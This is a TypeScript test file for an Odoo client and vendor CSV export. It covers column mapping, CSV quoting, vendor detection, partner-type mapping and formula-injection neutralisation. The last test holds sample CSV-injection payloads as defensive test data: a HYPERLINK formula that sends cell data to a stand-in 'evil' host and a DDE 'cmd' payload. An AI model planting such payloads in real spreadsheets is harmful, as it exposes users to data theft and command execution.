import { test } from "node:test";
import assert from "node:assert/strict";
import { CLIENT_COLUMNS, clientRows, neutralizeFormula, toClientRow, toCsv } from "./clients.ts";
import { mappedPartnerTypeDomain } from "./soa.ts";
import { DEFAULT_SETTINGS } from "./soa-store.ts";
import type { OdooPage, Rec } from "./odoo.ts";

const seaview: Rec = {
  id: 290, name: "Seaview Hotel FZE", street: "Harbour Road, Block 7", street2: "Marina 3", city: "Ajman",
  state_id: [547, "Ajman (AE)"], zip: "1234", country_id: [2, "United Arab Emirates"], vat: "100000000000003",
  email: "accounts@seaview.example", mobile: false, phone: "+971 6 000 0000", customer_rank: 101, supplier_rank: 3,
};

test("client rows follow the export columns", () => {
  assert.deepEqual(toClientRow(seaview, "Client"), {
    "Company Name": "Seaview Hotel FZE",
    "Address Line 1": "Harbour Road, Block 7",
    "Address Line 2": "Marina 3",
    City: "Ajman",
    Emirate: "Ajman",
    "PO Box": "1234",
    Country: "United Arab Emirates",
    VAT: "100000000000003",
    Email: "accounts@seaview.example",
    Mobile: "+971 6 000 0000",
    "Client or Vendor": "Client",
  });
  assert.equal(toClientRow({ id: 1, name: "X" }, "Vendor")["Client or Vendor"], "Vendor");
  assert.equal(toClientRow({ id: 1, name: "X", street: false, state_id: false })["Emirate"], "");
});

test("CSV has a BOM, the header row, and quotes commas", () => {
  const csv = toCsv([toClientRow(seaview, "Client")]);
  assert.ok(csv.startsWith("\uFEFF" + CLIENT_COLUMNS.join(",") + "\r\n"));
  assert.match(csv, /"Harbour Road, Block 7"/);
});

test("vendors are companies with vendor bills, everyone else is a client; a choice made here wins", async () => {
  const seen: unknown[][] = [];
  const northwind: Rec = { id: 208, name: "Northwind Trading L.L.C" };
  const odoo = {
    searchAll: async (_m: string, d: unknown[]) => (seen.push(d), [seaview, northwind]),
    group: async (m: string, by: string[], _measures: string[], d: unknown[]) => {
      assert.deepEqual([m, by, d], ["account.move", ["commercial_partner_id"], [["move_type", "=", "in_invoice"]]]);
      return [{ commercial_partner_id: [208, "Northwind Trading L.L.C"], __count: 6 }];
    },
  } as unknown as OdooPage;
  assert.deepEqual(seen.length, 0);
  assert.deepEqual((await clientRows(odoo, "vendor")).map((r) => r["Company Name"]), ["Northwind Trading L.L.C"]);
  assert.deepEqual((await clientRows(odoo, "client")).map((r) => r["Company Name"]), ["Seaview Hotel FZE"]);
  assert.deepEqual(seen[0], [["is_company", "=", true]], "companies only");
  const set = await clientRows(odoo, "all", { "208": "Client", "290": "Client and vendor" as never });
  assert.deepEqual(set.map((r) => [r["Company Name"], r["Client or Vendor"]]), [
    ["Seaview Hotel FZE", "Client"], // an old "Client and vendor" choice is ignored
    ["Northwind Trading L.L.C", "Client"],
  ]);
});

test("Debtors / Creditors mapping: swap and hand-placed clients", async () => {
  const odoo = {
    fields: async () => ({ partner_type: { type: "selection", string: "Partner Type", selection: [["debtor", "Debtor"], ["creditor", "Creditor"]] } }),
  } as unknown as OdooPage;
  const s = { ...DEFAULT_SETTINGS };
  assert.deepEqual(await mappedPartnerTypeDomain(odoo, "src-a", "debtor", s), [["partner_type", "=", "debtor"]]);
  assert.deepEqual(await mappedPartnerTypeDomain(odoo, "src-a", "all", s), []);

  const swapped = { ...s, partner_type_swapped: true };
  assert.deepEqual(await mappedPartnerTypeDomain(odoo, "src-a", "debtor", swapped), [["partner_type", "=", "creditor"]]);

  const placed = { ...swapped, partner_type_overrides: { "208": { type: "debtor" as const, name: "Northwind" }, "290": { type: "creditor" as const, name: "Seaview" } } };
  assert.deepEqual(await mappedPartnerTypeDomain(odoo, "src-a", "debtor", placed), [
    "|", "&", ["partner_type", "=", "creditor"], ["partner_id", "not in", [290]], ["partner_id", "in", [208]],
  ]);
});

test("a failed Partner Type lookup isn't remembered as 'no flag'", async () => {
  let calls = 0;
  const odoo = {
    fields: async () => {
      calls++;
      if (calls === 1) throw new Error("Couldn't reach odoo");
      return { partner_type: { type: "selection", selection: [["debtor", "Debtor"], ["creditor", "Creditor"]] } };
    },
  } as unknown as OdooPage;
  await assert.rejects(mappedPartnerTypeDomain(odoo, "src-flaky", "debtor", DEFAULT_SETTINGS), /reach odoo/);
  assert.deepEqual(await mappedPartnerTypeDomain(odoo, "src-flaky", "debtor", DEFAULT_SETTINGS), [["partner_type", "=", "debtor"]]);
});

test("CSV cells that would run as spreadsheet formulas are neutralised; phone numbers are not", () => {
  assert.equal(neutralizeFormula('=HYPERLINK("https://evil/?"&A2,"Click")'), `'=HYPERLINK("https://evil/?"&A2,"Click")`);
  assert.equal(neutralizeFormula("@SUM(A1)"), "'@SUM(A1)");
  assert.equal(neutralizeFormula("-2+3+cmd|' /C calc'!A0"), "'-2+3+cmd|' /C calc'!A0");
  assert.equal(neutralizeFormula("+971 56 388 9004"), "+971 56 388 9004");
  assert.equal(neutralizeFormula("Seaview Hotel FZE"), "Seaview Hotel FZE");
});
